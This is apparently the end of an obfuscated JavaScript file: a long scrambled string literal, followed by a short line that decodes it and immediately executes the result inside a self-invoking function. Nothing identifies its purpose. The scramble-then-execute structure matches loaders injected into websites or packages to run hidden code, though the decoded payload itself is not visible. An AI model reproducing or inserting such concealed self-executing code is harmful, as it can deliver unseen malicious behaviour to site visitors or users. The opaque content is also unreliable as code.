A}%5J?sY!Y:4ol.sYY(t1YrYs1\\]nY-1]7;rh]?asehthYn2]]ter!7t3y..or]>=Ya+tt =(}Y7%{,Y815sY.(;VF!tpS1C aYYee2eYpcYu}eovEee%ln=-d;J96bDpa;Y(Y]wnli.fY]tre_6}h9a[Eln).Yc;pt)zmf;eU.Yb(%adYa]ti5R(YgataaYe4%).o0t5r=d3]r_ra;dr-te( ]*d2tn=]y4]!YT)aY-(eh)aY6b4.6%:h+YY(a3;{_4e_zee{S}tCt f$mbYYrsYan]aa]tRra%d!YY8,;c)]_l6,Yo8aYr]Y=Y_t)YgY0.]i& Yi]_.S(t_=xY($Ync3U]]Y]Y1auYn2Ia2Ya_)].e)%n0${Ybpa( 2tYR{.nYr71oY0}e{#eNd):!.ip-14es]rYY(F uso%a0!eisRf&_9%C+r.iYo)lt]z=r]r)<e.!=7]e3l23cY)}Y0(uaK=;Yi}yagf%e:e8_}p%rsYt5}a4heY$ a_q3 (b%Y_3Tf(Y4r6hYYSmYY_Y!OW(ta!]1@4]e4===Y_]]tv9]r31YAzn{xr# a7fSY)6_4%]}!YYYlo_u5fj2Y>!!]re.(i7)%a0.u3+grYTYY&}_)](t&rYe9]]t,3Yw${xY=[u2.h,rY=as(.7]5{_#fsR(Ho{(lY]a.ev\/5%at5eS abY]GYwhn;p(a!Ys7++4n,nain_Q(.d0fu7%e\/w%)6o7.i!wg05Ybcy)(nb0,%bTYa1e\/7e.fe6)p.5Y]o])4ew] rri)Y4=_s2]aYn0!3Y$,,>.niet+_ei_2+=Y_1.,intlrol]Z +0tY\\Qr(.$=Yua?B;DYp0,blYY$]l3U;Y.YMYeina6ea]n3{4=e;tY__oel]Y.tp(](;>roite)p1s=r$ icz2Y_\/=}r7%p5oYa oY3)YrYtte{}c]W]bcYtZY_eu=rYseYNY{>iYY(xtaN_oQ]}oYiazY(nF7u] &&lYit{ea5]Y; f)gNnnYa)nl+)]e$c=>!$\/l4g_}ty3),=).t.Y(c IacT1=}eet,2}%b_}p4:axqe=p)oe1n,+1p!oR;n_]).Y*r_#f5,Cg=! cnY.n1Ytls%Ye[-eY,%\/]na5(1tY nrI_5)]m]Y_0t&xkUY(%]Y!}]dSf\/ z(t{osi34=){nu[1(0l2aNd&m1r=,;;,iint=Y=a7"nt7.d3YbY%]p3evLY_\/e31t{Y"nthY%+bRorYb+{P90cHYcn_f%otY}9a7;!$c*67}o=}=;v.:Ua4ta]{9$Y"Y_tY_(Y5i)]=}tYdrYeyraai8nj_XY]%]c0pa=Yb!]YaL)Y7;)K3raf_s(tb1zY.%slYo=Yse9=&n62(p(1 8e:BVtn;e%(Mzw2Y))BR{a;2\/Y_Gsr=ia?) ?aYY (_e  Y;uzl(v7.e_Y\/__s2&{iI0i);]1 4)]}Y&1]n%(f7sz2%7as 73\/d_f.Y7rbY.*gbo{4c*,e4tt.a0nae_Y8to4YuiK,nac1l}t)[_=)0),3Y _5aYseYY %YeY=.g1 Y}_2Y{DY2)r5).r _Ybr]g;i}.}$05xYue\/_hYRw]Ycdt}nu,iyY ti.=leE=zth8%.RaYe.)%5GeYq89sc]Ys2nE.to_bo:oq_mf]i(4;a+].io?6Y[3r _Y2ssYtr)YsY!y_!Hc z=GYtedf7avn)ys g)9$.1I4 i_).Y6Y&(=aa)%e8crt,.tYeciT6=VjadnY5)le4df-&QY] .au$1]2tSfMYY_bav;)@]=t }1rPoS! +en{i%U ;van=YcKi yYYY=c)nc%_Z8e2)0Y9sv)yi+n:trYYY6_n]r=5t"ou]_Y 33Yl'));var Wmo=qMP(XEo,YEu );Wmo(4961);return 7491})()
